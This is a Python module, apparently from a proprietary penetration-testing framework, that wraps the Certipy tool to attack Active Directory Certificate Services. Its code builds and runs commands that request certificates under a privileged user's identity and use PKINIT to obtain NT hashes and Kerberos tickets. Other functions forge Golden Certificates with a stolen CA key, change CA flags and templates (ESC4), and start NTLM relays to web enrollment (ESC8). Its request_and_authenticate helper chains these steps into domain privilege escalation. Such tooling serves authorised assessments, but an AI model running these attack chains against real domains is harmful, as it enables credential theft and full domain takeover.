"""
winxploit.modules.ad.adcs.certipy_wrapper - Certipy Tool Wrapper
=================================================================

Utility class that wraps the `Certipy <https://github.com/ly4k/Certipy>`_
tool for Active Directory Certificate Services (AD CS) enumeration and
exploitation.  This is **not** a BaseModule -- it is a helper consumed by
the ESC and enumerator modules.

Certipy is the de-facto standard tool for ADCS auditing.  This wrapper
handles:

* Building correct command-line invocations for every Certipy sub-command
  (``find``, ``req``, ``auth``, ``forge``, ``ca``, ``relay``, ``template``).
* Normalising authentication parameters (password, NTLM hash, Kerberos
  ticket).
* Parsing structured JSON/text output into Python dicts.
* Providing fallback parsing when Certipy output format changes between
  versions.

**Thread-safety**: instances are *not* thread-safe.  Create one wrapper
per concurrent operation.

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import json
import re
import shlex
from dataclasses import dataclass, field
from typing import Any

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_CERTIPY_BIN = "certipy"

# Common Certipy exit codes
_EXIT_OK = 0
_EXIT_AUTH_FAILURE = 1
_EXIT_NOT_FOUND = 2

# Regex patterns for parsing Certipy text output
_RE_CA_LINE = re.compile(
    r"^\s*CA Name\s*:\s*(.+)$", re.MULTILINE
)
_RE_TEMPLATE_LINE = re.compile(
    r"^\s*Template Name\s*:\s*(.+)$", re.MULTILINE
)
_RE_VULN_LINE = re.compile(
    r"^\s*\[!\]\s*Vulnerabilities\s*$", re.MULTILINE
)
_RE_ESC_TAG = re.compile(
    r"ESC(\d+)", re.IGNORECASE
)
_RE_CERT_HASH = re.compile(
    r"Certificate\s+(?:Thumbprint|Hash)\s*:\s*([0-9a-fA-F]+)"
)
_RE_NT_HASH = re.compile(
    r"Got\s+(?:NT\s+)?hash\s+for\s+'?([^']+)'?\s*:\s*([0-9a-fA-F]{32})",
    re.IGNORECASE,
)
_RE_PFX_PATH = re.compile(
    r"(?:Saved|Written|Certificate)\s+.*?(?:to|file)\s+'?([^\s']+\.pfx)'?",
    re.IGNORECASE,
)
_RE_CCACHE_PATH = re.compile(
    r"(?:Saved|Written|Ticket)\s+.*?(?:to|file)\s+'?([^\s']+\.ccache)'?",
    re.IGNORECASE,
)
_RE_ERROR_MSG = re.compile(
    r"\[-\]\s*(.*)", re.MULTILINE
)


# ---------------------------------------------------------------------------
# Data classes for structured Certipy results
# ---------------------------------------------------------------------------


@dataclass(slots=True)
class CertificateAuthority:
    """Represents a Certificate Authority discovered during enumeration."""

    ca_name: str = ""
    dns_name: str = ""
    certificate_subject: str = ""
    certificate_serial: str = ""
    certificate_validity_start: str = ""
    certificate_validity_end: str = ""
    web_enrollment: str = ""
    user_specified_san: str = ""
    request_disposition: str = ""
    enforce_encryption_for_requests: str = ""
    permissions: dict[str, Any] = field(default_factory=dict)
    vulnerabilities: list[str] = field(default_factory=list)


@dataclass(slots=True)
class CertificateTemplate:
    """Represents a certificate template discovered during enumeration."""

    template_name: str = ""
    display_name: str = ""
    enabled: bool = True
    client_authentication: bool = False
    enrollee_supplies_subject: bool = False
    any_purpose: bool = False
    extended_key_usage: list[str] = field(default_factory=list)
    enrollment_permissions: dict[str, Any] = field(default_factory=dict)
    write_permissions: dict[str, Any] = field(default_factory=dict)
    enrollment_agent: bool = False
    requires_manager_approval: bool = False
    authorized_signatures_required: int = 0
    no_security_extension: bool = False
    schema_version: int = 1
    validity_period: str = ""
    renewal_period: str = ""
    vulnerabilities: list[str] = field(default_factory=list)


@dataclass(slots=True)
class CertipyFindResult:
    """Aggregated result of a ``certipy find`` operation."""

    cas: list[CertificateAuthority] = field(default_factory=list)
    templates: list[CertificateTemplate] = field(default_factory=list)
    vulnerable_templates: list[CertificateTemplate] = field(default_factory=list)
    raw_json: dict[str, Any] = field(default_factory=dict)
    raw_text: str = ""
    errors: list[str] = field(default_factory=list)


@dataclass(slots=True)
class CertipyReqResult:
    """Result of a ``certipy req`` (certificate request) operation."""

    success: bool = False
    pfx_path: str = ""
    certificate_thumbprint: str = ""
    subject: str = ""
    raw_output: str = ""
    errors: list[str] = field(default_factory=list)


@dataclass(slots=True)
class CertipyAuthResult:
    """Result of a ``certipy auth`` (PKINIT authentication) operation."""

    success: bool = False
    nt_hash: str = ""
    username: str = ""
    ccache_path: str = ""
    tgt_obtained: bool = False
    raw_output: str = ""
    errors: list[str] = field(default_factory=list)


@dataclass(slots=True)
class CertipyForgeResult:
    """Result of a ``certipy forge`` (Golden Certificate) operation."""

    success: bool = False
    pfx_path: str = ""
    forged_for: str = ""
    raw_output: str = ""
    errors: list[str] = field(default_factory=list)


# ---------------------------------------------------------------------------
# CertipyWrapper
# ---------------------------------------------------------------------------


class CertipyWrapper:
    """Wraps the Certipy CLI tool for ADCS enumeration and exploitation.

    This utility class constructs Certipy command lines, executes them
    through the Winxploit session abstraction, and parses the resulting
    output into structured Python objects.

    Example::

        wrapper = CertipyWrapper(
            target="dc01.corp.local",
            domain="corp.local",
            username="lowpriv",
            password="Summer2024!",
        )
        find_result = await wrapper.find(session)
        for tpl in find_result.vulnerable_templates:
            print(f"Vulnerable: {tpl.template_name} -> {tpl.vulnerabilities}")
    """

    def __init__(
        self,
        target: str,
        domain: str,
        username: str,
        password: str | None = None,
        ntlm_hash: str | None = None,
        certipy_bin: str = _CERTIPY_BIN,
        ldap_port: int = 389,
        timeout: int = 120,
        debug: bool = False,
    ) -> None:
        self.target = target
        self.domain = domain
        self.username = username
        self.password = password
        self.ntlm_hash = ntlm_hash
        self.certipy_bin = certipy_bin
        self.ldap_port = ldap_port
        self.timeout = timeout
        self.debug = debug

    # ------------------------------------------------------------------
    # Authentication helpers
    # ------------------------------------------------------------------

    def _build_auth_args(self) -> list[str]:
        """Build the authentication portion of a Certipy command."""
        args: list[str] = []
        identity = f"{self.domain}/{self.username}"
        if self.password:
            identity += f":{self.password}"
        args.append(identity)
        args.extend(["-target", self.target])
        if self.ntlm_hash:
            normalized = self._normalize_hash(self.ntlm_hash)
            args.extend(["-hashes", normalized])
        return args

    @staticmethod
    def _normalize_hash(ntlm_hash: str) -> str:
        """Ensure NTLM hash is in ``LM:NT`` format."""
        if ":" in ntlm_hash:
            return ntlm_hash
        if len(ntlm_hash) == 32:
            return f"aad3b435b51404eeaad3b435b51404ee:{ntlm_hash}"
        return ntlm_hash

    def _build_base_cmd(self, subcommand: str) -> list[str]:
        """Construct the base command list for a Certipy sub-command."""
        cmd = [self.certipy_bin, subcommand]
        cmd.extend(self._build_auth_args())
        if self.debug:
            cmd.append("-debug")
        return cmd

    @staticmethod
    def _cmd_to_string(cmd: list[str]) -> str:
        """Convert a command list to a shell-safe string."""
        return " ".join(shlex.quote(c) for c in cmd)

    # ------------------------------------------------------------------
    # Session execution helper
    # ------------------------------------------------------------------

    async def _exec(
        self, session: Any, command: str
    ) -> tuple[str, str, int]:
        """Execute a command via the session and return (stdout, stderr, rc)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    # ==================================================================
    # find -- Enumerate CAs, templates, and vulnerabilities
    # ==================================================================

    async def find(
        self,
        session: Any,
        *,
        vulnerable: bool = True,
        json_output: bool = True,
        stdout_output: bool = False,
        old_bloodhound: bool = False,
        scheme: str = "ldaps",
    ) -> CertipyFindResult:
        """Run ``certipy find`` to enumerate the ADCS environment.

        Args:
            session:         Active Winxploit session.
            vulnerable:      Only show vulnerable templates (``-vulnerable``).
            json_output:     Request JSON output (``-json``).
            stdout_output:   Request stdout output (``-stdout``).
            old_bloodhound:  Use old BloodHound format.
            scheme:          LDAP scheme (``ldap`` or ``ldaps``).

        Returns:
            A :class:`CertipyFindResult` with parsed enumeration data.
        """
        cmd = self._build_base_cmd("find")
        if vulnerable:
            cmd.append("-vulnerable")
        if json_output:
            cmd.append("-json")
        if stdout_output:
            cmd.append("-stdout")
        if old_bloodhound:
            cmd.append("-old-bloodhound")
        cmd.extend(["-scheme", scheme])
        cmd.extend(["-dc-ip", self.target])

        cmd_str = self._cmd_to_string(cmd)
        stdout, stderr, rc = await self._exec(session, cmd_str)

        result = CertipyFindResult(raw_text=stdout)
        combined = stdout + "\n" + stderr

        # Collect errors
        for m in _RE_ERROR_MSG.finditer(combined):
            result.errors.append(m.group(1).strip())

        # Try JSON parsing first
        if json_output:
            parsed = self._try_parse_json(stdout)
            if parsed:
                result.raw_json = parsed
                result.cas = self._extract_cas_from_json(parsed)
                result.templates = self._extract_templates_from_json(parsed)
                result.vulnerable_templates = [
                    t for t in result.templates if t.vulnerabilities
                ]
                return result

        # Fallback to text parsing
        result.cas = self._extract_cas_from_text(stdout)
        result.templates = self._extract_templates_from_text(stdout)
        result.vulnerable_templates = [
            t for t in result.templates if t.vulnerabilities
        ]
        return result

    # ==================================================================
    # req -- Request a certificate
    # ==================================================================

    async def req(
        self,
        session: Any,
        *,
        ca: str,
        template: str,
        upn: str | None = None,
        dns: str | None = None,
        subject: str | None = None,
        alt: str | None = None,
        on_behalf_of: str | None = None,
        pfx: str | None = None,
        retrieve: int | None = None,
        key_size: int = 2048,
        scheme: str = "ldaps",
    ) -> CertipyReqResult:
        """Run ``certipy req`` to request a certificate from a CA.

        Args:
            session:      Active Winxploit session.
            ca:           Certificate Authority name.
            template:     Certificate template name.
            upn:          User Principal Name for SAN.
            dns:          DNS name for SAN.
            subject:      Subject for the certificate.
            alt:          Alternative name.
            on_behalf_of: Request on behalf of another user (enrollment agent).
            pfx:          Path to PFX file (for enrollment agent).
            retrieve:     Request ID to retrieve (for pending requests).
            key_size:     RSA key size.
            scheme:       LDAP scheme.

        Returns:
            A :class:`CertipyReqResult` with the request outcome.
        """
        cmd = self._build_base_cmd("req")
        cmd.extend(["-ca", ca])
        cmd.extend(["-template", template])
        cmd.extend(["-dc-ip", self.target])
        cmd.extend(["-scheme", scheme])
        cmd.extend(["-key-size", str(key_size)])

        if upn:
            cmd.extend(["-upn", upn])
        if dns:
            cmd.extend(["-dns", dns])
        if subject:
            cmd.extend(["-subject", subject])
        if alt:
            cmd.extend(["-alt", alt])
        if on_behalf_of:
            cmd.extend(["-on-behalf-of", on_behalf_of])
        if pfx:
            cmd.extend(["-pfx", pfx])
        if retrieve is not None:
            cmd.extend(["-retrieve", str(retrieve)])

        cmd_str = self._cmd_to_string(cmd)
        stdout, stderr, rc = await self._exec(session, cmd_str)

        result = CertipyReqResult(raw_output=stdout)
        combined = stdout + "\n" + stderr

        # Collect errors
        for m in _RE_ERROR_MSG.finditer(combined):
            result.errors.append(m.group(1).strip())

        # Parse PFX path
        pfx_match = _RE_PFX_PATH.search(combined)
        if pfx_match:
            result.pfx_path = pfx_match.group(1)
            result.success = True

        # Parse certificate thumbprint
        thumb_match = _RE_CERT_HASH.search(combined)
        if thumb_match:
            result.certificate_thumbprint = thumb_match.group(1)

        # Detect success from output text
        if not result.success:
            success_indicators = [
                "successfully requested",
                "got certificate",
                "certificate written",
                "saved to",
            ]
            lower = combined.lower()
            result.success = any(ind in lower for ind in success_indicators)

        return result

    # ==================================================================
    # auth -- Authenticate with a certificate (PKINIT)
    # ==================================================================

    async def auth(
        self,
        session: Any,
        *,
        pfx: str,
        username: str | None = None,
        domain: str | None = None,
        dc_ip: str | None = None,
        ldap_shell: bool = False,
    ) -> CertipyAuthResult:
        """Run ``certipy auth`` to obtain a TGT and/or NT hash via PKINIT.

        Args:
            session:     Active Winxploit session.
            pfx:         Path to PFX certificate file.
            username:    Target username (override embedded UPN).
            domain:      Target domain (override embedded domain).
            dc_ip:       Domain Controller IP.
            ldap_shell:  Open an LDAP shell instead of extracting hash.

        Returns:
            A :class:`CertipyAuthResult` with the authentication outcome.
        """
        cmd = [self.certipy_bin, "auth", "-pfx", pfx]
        if username:
            cmd.extend(["-username", username])
        if domain:
            cmd.extend(["-domain", domain])
        dc = dc_ip or self.target
        cmd.extend(["-dc-ip", dc])
        if ldap_shell:
            cmd.append("-ldap-shell")
        if self.debug:
            cmd.append("-debug")

        cmd_str = self._cmd_to_string(cmd)
        stdout, stderr, rc = await self._exec(session, cmd_str)

        result = CertipyAuthResult(raw_output=stdout)
        combined = stdout + "\n" + stderr

        # Collect errors
        for m in _RE_ERROR_MSG.finditer(combined):
            result.errors.append(m.group(1).strip())

        # Parse NT hash
        hash_match = _RE_NT_HASH.search(combined)
        if hash_match:
            result.username = hash_match.group(1).strip()
            result.nt_hash = hash_match.group(2).strip()
            result.success = True

        # Parse ccache path
        ccache_match = _RE_CCACHE_PATH.search(combined)
        if ccache_match:
            result.ccache_path = ccache_match.group(1)
            result.tgt_obtained = True
            result.success = True

        # Detect success from output text
        if not result.success:
            success_indicators = [
                "got hash",
                "using principal",
                "saved credential cache",
            ]
            lower = combined.lower()
            result.success = any(ind in lower for ind in success_indicators)

        return result

    # ==================================================================
    # forge -- Forge a certificate (Golden Certificate attack)
    # ==================================================================

    async def forge(
        self,
        session: Any,
        *,
        ca_pfx: str,
        upn: str | None = None,
        dns: str | None = None,
        subject: str | None = None,
        issuer: str | None = None,
        serial: str | None = None,
        crl: str | None = None,
        out: str | None = None,
    ) -> CertipyForgeResult:
        """Run ``certipy forge`` to create a forged certificate.

        This is the *Golden Certificate* attack -- it uses a stolen CA
        private key (PKCS#12) to sign arbitrary certificates.

        Args:
            session:  Active Winxploit session.
            ca_pfx:   Path to the CA's PKCS#12 (.pfx) file.
            upn:      UPN for the forged certificate.
            dns:      DNS name for the forged certificate.
            subject:  Subject DN for the forged certificate.
            issuer:   Issuer DN (defaults to the CA's subject).
            serial:   Certificate serial number (defaults to random).
            crl:      CRL distribution point.
            out:      Output PFX file path.

        Returns:
            A :class:`CertipyForgeResult` with the forge outcome.
        """
        cmd = [self.certipy_bin, "forge", "-ca-pfx", ca_pfx]
        if upn:
            cmd.extend(["-upn", upn])
        if dns:
            cmd.extend(["-dns", dns])
        if subject:
            cmd.extend(["-subject", subject])
        if issuer:
            cmd.extend(["-issuer", issuer])
        if serial:
            cmd.extend(["-serial", serial])
        if crl:
            cmd.extend(["-crl", crl])
        if out:
            cmd.extend(["-out", out])
        if self.debug:
            cmd.append("-debug")

        cmd_str = self._cmd_to_string(cmd)
        stdout, stderr, rc = await self._exec(session, cmd_str)

        result = CertipyForgeResult(raw_output=stdout)
        combined = stdout + "\n" + stderr

        # Collect errors
        for m in _RE_ERROR_MSG.finditer(combined):
            result.errors.append(m.group(1).strip())

        # Parse output PFX path
        pfx_match = _RE_PFX_PATH.search(combined)
        if pfx_match:
            result.pfx_path = pfx_match.group(1)
            result.success = True

        if upn:
            result.forged_for = upn
        elif subject:
            result.forged_for = subject

        return result

    # ==================================================================
    # ca -- CA management operations
    # ==================================================================

    async def ca_add_officer(
        self,
        session: Any,
        *,
        ca: str,
        officer: str | None = None,
    ) -> tuple[bool, str]:
        """Add an officer (ManageCertificates) to a CA.

        Returns:
            Tuple of (success, raw_output).
        """
        cmd = self._build_base_cmd("ca")
        cmd.extend(["-ca", ca])
        cmd.append("-add-officer")
        if officer:
            cmd.extend(["-officer", officer])
        cmd.extend(["-dc-ip", self.target])

        cmd_str = self._cmd_to_string(cmd)
        stdout, stderr, rc = await self._exec(session, cmd_str)
        combined = stdout + "\n" + stderr
        success = rc == 0 and "successfully" in combined.lower()
        return success, combined

    async def ca_enable_flag(
        self,
        session: Any,
        *,
        ca: str,
        flag: str = "EDITF_ATTRIBUTESUBJECTALTNAME2",
    ) -> tuple[bool, str]:
        """Enable a configuration flag on a CA.

        Returns:
            Tuple of (success, raw_output).
        """
        cmd = self._build_base_cmd("ca")
        cmd.extend(["-ca", ca])
        cmd.extend(["-enable-flag", flag])
        cmd.extend(["-dc-ip", self.target])

        cmd_str = self._cmd_to_string(cmd)
        stdout, stderr, rc = await self._exec(session, cmd_str)
        combined = stdout + "\n" + stderr
        success = rc == 0 and "successfully" in combined.lower()
        return success, combined

    async def ca_disable_flag(
        self,
        session: Any,
        *,
        ca: str,
        flag: str = "EDITF_ATTRIBUTESUBJECTALTNAME2",
    ) -> tuple[bool, str]:
        """Disable a configuration flag on a CA (for cleanup).

        Returns:
            Tuple of (success, raw_output).
        """
        cmd = self._build_base_cmd("ca")
        cmd.extend(["-ca", ca])
        cmd.extend(["-disable-flag", flag])
        cmd.extend(["-dc-ip", self.target])

        cmd_str = self._cmd_to_string(cmd)
        stdout, stderr, rc = await self._exec(session, cmd_str)
        combined = stdout + "\n" + stderr
        success = rc == 0 and "successfully" in combined.lower()
        return success, combined

    async def ca_issue_request(
        self,
        session: Any,
        *,
        ca: str,
        request_id: int,
    ) -> tuple[bool, str]:
        """Issue (approve) a pending certificate request.

        Returns:
            Tuple of (success, raw_output).
        """
        cmd = self._build_base_cmd("ca")
        cmd.extend(["-ca", ca])
        cmd.extend(["-issue-request", str(request_id)])
        cmd.extend(["-dc-ip", self.target])

        cmd_str = self._cmd_to_string(cmd)
        stdout, stderr, rc = await self._exec(session, cmd_str)
        combined = stdout + "\n" + stderr
        success = rc == 0 and "successfully" in combined.lower()
        return success, combined

    # ==================================================================
    # template -- Template modification operations
    # ==================================================================

    async def template_modify(
        self,
        session: Any,
        *,
        template: str,
        save_old: bool = True,
        configuration: str | None = None,
    ) -> tuple[bool, str]:
        """Modify a certificate template to make it vulnerable (ESC4 path).

        Args:
            session:        Active session.
            template:       Template name to modify.
            save_old:       Save the original configuration for rollback.
            configuration:  JSON configuration string for the template.

        Returns:
            Tuple of (success, raw_output).
        """
        cmd = self._build_base_cmd("template")
        cmd.extend(["-template", template])
        cmd.extend(["-dc-ip", self.target])
        if save_old:
            cmd.append("-save-old")
        if configuration:
            cmd.extend(["-configuration", configuration])

        cmd_str = self._cmd_to_string(cmd)
        stdout, stderr, rc = await self._exec(session, cmd_str)
        combined = stdout + "\n" + stderr
        success = rc == 0 and "successfully" in combined.lower()
        return success, combined

    async def template_restore(
        self,
        session: Any,
        *,
        template: str,
        configuration: str,
    ) -> tuple[bool, str]:
        """Restore a template from a saved configuration (cleanup).

        Returns:
            Tuple of (success, raw_output).
        """
        cmd = self._build_base_cmd("template")
        cmd.extend(["-template", template])
        cmd.extend(["-configuration", configuration])
        cmd.extend(["-dc-ip", self.target])

        cmd_str = self._cmd_to_string(cmd)
        stdout, stderr, rc = await self._exec(session, cmd_str)
        combined = stdout + "\n" + stderr
        success = rc == 0 and "successfully" in combined.lower()
        return success, combined

    # ==================================================================
    # relay -- NTLM relay to ADCS endpoints (ESC8 / ESC11)
    # ==================================================================

    async def relay_start(
        self,
        session: Any,
        *,
        ca: str,
        template: str = "DomainController",
        target_ip: str | None = None,
        port: int = 80,
    ) -> tuple[bool, str]:
        """Start Certipy's NTLM relay server targeting an ADCS endpoint.

        This starts the relay listener in the background.  Coercion of the
        target must be performed separately.

        Returns:
            Tuple of (success, raw_output).
        """
        target = target_ip or self.target
        cmd = [
            self.certipy_bin, "relay",
            "-ca", ca,
            "-template", template,
            "-target", f"http://{target}:{port}/certsrv/certfnsh.asp",
        ]
        if self.debug:
            cmd.append("-debug")

        cmd_str = self._cmd_to_string(cmd)
        stdout, stderr, rc = await self._exec(session, cmd_str)
        combined = stdout + "\n" + stderr
        success = "relay" in combined.lower() or rc == 0
        return success, combined

    # ==================================================================
    # Output parsing helpers
    # ==================================================================

    @staticmethod
    def _try_parse_json(text: str) -> dict[str, Any] | None:
        """Attempt to parse Certipy JSON output from mixed stdout."""
        # Certipy may embed JSON in stdout with extra text around it
        # Try to find the outermost JSON object
        brace_start = text.find("{")
        if brace_start == -1:
            return None
        # Find matching closing brace
        depth = 0
        for i, ch in enumerate(text[brace_start:], start=brace_start):
            if ch == "{":
                depth += 1
            elif ch == "}":
                depth -= 1
                if depth == 0:
                    try:
                        return json.loads(text[brace_start : i + 1])
                    except json.JSONDecodeError:
                        return None
        return None

    @staticmethod
    def _extract_cas_from_json(
        data: dict[str, Any],
    ) -> list[CertificateAuthority]:
        """Extract CA information from parsed Certipy JSON."""
        cas: list[CertificateAuthority] = []
        raw_cas = data.get("Certificate Authorities", {})
        if isinstance(raw_cas, dict):
            for _idx, ca_data in raw_cas.items():
                if not isinstance(ca_data, dict):
                    continue
                ca = CertificateAuthority(
                    ca_name=ca_data.get("CA Name", ""),
                    dns_name=ca_data.get("DNS Name", ""),
                    certificate_subject=ca_data.get("Certificate Subject", ""),
                    certificate_serial=ca_data.get("Certificate Serial Number", ""),
                    certificate_validity_start=ca_data.get(
                        "Certificate Validity Start", ""
                    ),
                    certificate_validity_end=ca_data.get(
                        "Certificate Validity End", ""
                    ),
                    web_enrollment=ca_data.get("Web Enrollment", ""),
                    user_specified_san=ca_data.get("User Specified SAN", ""),
                    request_disposition=ca_data.get("Request Disposition", ""),
                    enforce_encryption_for_requests=ca_data.get(
                        "Enforce Encryption for Requests", ""
                    ),
                    permissions=ca_data.get("Permissions", {}),
                    vulnerabilities=ca_data.get("Vulnerabilities", []),
                )
                cas.append(ca)
        return cas

    @staticmethod
    def _extract_templates_from_json(
        data: dict[str, Any],
    ) -> list[CertificateTemplate]:
        """Extract template information from parsed Certipy JSON."""
        templates: list[CertificateTemplate] = []
        raw_templates = data.get("Certificate Templates", {})
        if isinstance(raw_templates, dict):
            for _idx, tpl_data in raw_templates.items():
                if not isinstance(tpl_data, dict):
                    continue
                ekus = tpl_data.get("Extended Key Usage", [])
                if isinstance(ekus, str):
                    ekus = [ekus]
                tpl = CertificateTemplate(
                    template_name=tpl_data.get("Template Name", ""),
                    display_name=tpl_data.get("Display Name", ""),
                    enabled=tpl_data.get("Enabled", True),
                    client_authentication=tpl_data.get(
                        "Client Authentication", False
                    ),
                    enrollee_supplies_subject=tpl_data.get(
                        "Enrollee Supplies Subject", False
                    ),
                    any_purpose=tpl_data.get("Any Purpose", False),
                    extended_key_usage=ekus,
                    enrollment_permissions=tpl_data.get(
                        "Enrollment Permissions", {}
                    ),
                    write_permissions=tpl_data.get("Object Control Permissions", {}),
                    enrollment_agent=tpl_data.get(
                        "This certificate can be used as enrollment agent", False
                    ),
                    requires_manager_approval=tpl_data.get(
                        "Requires Manager Approval", False
                    ),
                    authorized_signatures_required=tpl_data.get(
                        "Authorized Signatures Required", 0
                    ),
                    no_security_extension=tpl_data.get(
                        "No Security Extension", False
                    ),
                    schema_version=tpl_data.get("Schema Version", 1),
                    validity_period=tpl_data.get("Validity Period", ""),
                    renewal_period=tpl_data.get("Renewal Period", ""),
                    vulnerabilities=tpl_data.get("Vulnerabilities", []),
                )
                templates.append(tpl)
        return templates

    @staticmethod
    def _extract_cas_from_text(text: str) -> list[CertificateAuthority]:
        """Extract CA information from Certipy text output (fallback)."""
        cas: list[CertificateAuthority] = []
        for match in _RE_CA_LINE.finditer(text):
            ca_name = match.group(1).strip()
            if ca_name:
                ca = CertificateAuthority(ca_name=ca_name)
                # Try to find vulnerabilities near this CA entry
                pos = match.end()
                next_ca = _RE_CA_LINE.search(text, pos)
                section = text[pos : next_ca.start() if next_ca else len(text)]
                for esc_match in _RE_ESC_TAG.finditer(section):
                    vuln_tag = f"ESC{esc_match.group(1)}"
                    if vuln_tag not in ca.vulnerabilities:
                        ca.vulnerabilities.append(vuln_tag)
                cas.append(ca)
        return cas

    @staticmethod
    def _extract_templates_from_text(
        text: str,
    ) -> list[CertificateTemplate]:
        """Extract template information from Certipy text output (fallback)."""
        templates: list[CertificateTemplate] = []
        for match in _RE_TEMPLATE_LINE.finditer(text):
            tpl_name = match.group(1).strip()
            if tpl_name:
                tpl = CertificateTemplate(template_name=tpl_name)
                # Try to find vulnerabilities near this template entry
                pos = match.end()
                next_tpl = _RE_TEMPLATE_LINE.search(text, pos)
                section = text[pos : next_tpl.start() if next_tpl else len(text)]

                # Check for ESC tags
                for esc_match in _RE_ESC_TAG.finditer(section):
                    vuln_tag = f"ESC{esc_match.group(1)}"
                    if vuln_tag not in tpl.vulnerabilities:
                        tpl.vulnerabilities.append(vuln_tag)

                # Check key properties from text
                if re.search(
                    r"Enrollee Supplies Subject\s*:\s*True", section, re.IGNORECASE
                ):
                    tpl.enrollee_supplies_subject = True
                if re.search(
                    r"Client Authentication\s*:\s*True", section, re.IGNORECASE
                ):
                    tpl.client_authentication = True
                if re.search(
                    r"Any Purpose\s*:\s*True", section, re.IGNORECASE
                ):
                    tpl.any_purpose = True

                templates.append(tpl)
        return templates

    # ==================================================================
    # General output parsing
    # ==================================================================

    def parse_output(self, raw_output: str) -> dict[str, Any]:
        """Parse arbitrary Certipy output into a structured dictionary.

        Attempts JSON parsing first, then falls back to regex-based text
        extraction.

        Args:
            raw_output: Raw stdout/stderr from Certipy.

        Returns:
            A dictionary with parsed information.  Keys depend on the
            content detected.
        """
        parsed: dict[str, Any] = {
            "raw": raw_output,
            "errors": [],
            "certificates": [],
            "hashes": [],
        }

        # Collect errors
        for m in _RE_ERROR_MSG.finditer(raw_output):
            parsed["errors"].append(m.group(1).strip())

        # Try JSON
        json_data = self._try_parse_json(raw_output)
        if json_data:
            parsed["json"] = json_data

        # Extract NT hashes
        for m in _RE_NT_HASH.finditer(raw_output):
            parsed["hashes"].append({
                "username": m.group(1).strip(),
                "nt_hash": m.group(2).strip(),
            })

        # Extract PFX paths
        pfx_paths: list[str] = []
        for m in _RE_PFX_PATH.finditer(raw_output):
            pfx_paths.append(m.group(1))
        if pfx_paths:
            parsed["pfx_files"] = pfx_paths

        # Extract ccache paths
        ccache_paths: list[str] = []
        for m in _RE_CCACHE_PATH.finditer(raw_output):
            ccache_paths.append(m.group(1))
        if ccache_paths:
            parsed["ccache_files"] = ccache_paths

        # Extract certificate thumbprints
        for m in _RE_CERT_HASH.finditer(raw_output):
            parsed["certificates"].append({
                "thumbprint": m.group(1).strip(),
            })

        return parsed

    # ==================================================================
    # Convenience: full attack chain helpers
    # ==================================================================

    async def request_and_authenticate(
        self,
        session: Any,
        *,
        ca: str,
        template: str,
        upn: str,
        scheme: str = "ldaps",
    ) -> tuple[CertipyReqResult, CertipyAuthResult | None]:
        """Convenience method: request a cert, then authenticate with it.

        This is the core two-step exploitation flow for most ESC variants:
        1. Request a certificate with a privileged SAN.
        2. Use PKINIT to authenticate and obtain an NT hash or TGT.

        Returns:
            Tuple of (request_result, auth_result_or_None).
        """
        req_result = await self.req(
            session,
            ca=ca,
            template=template,
            upn=upn,
            scheme=scheme,
        )
        if not req_result.success or not req_result.pfx_path:
            return req_result, None

        auth_result = await self.auth(
            session,
            pfx=req_result.pfx_path,
            domain=self.domain,
            dc_ip=self.target,
        )
        return req_result, auth_result
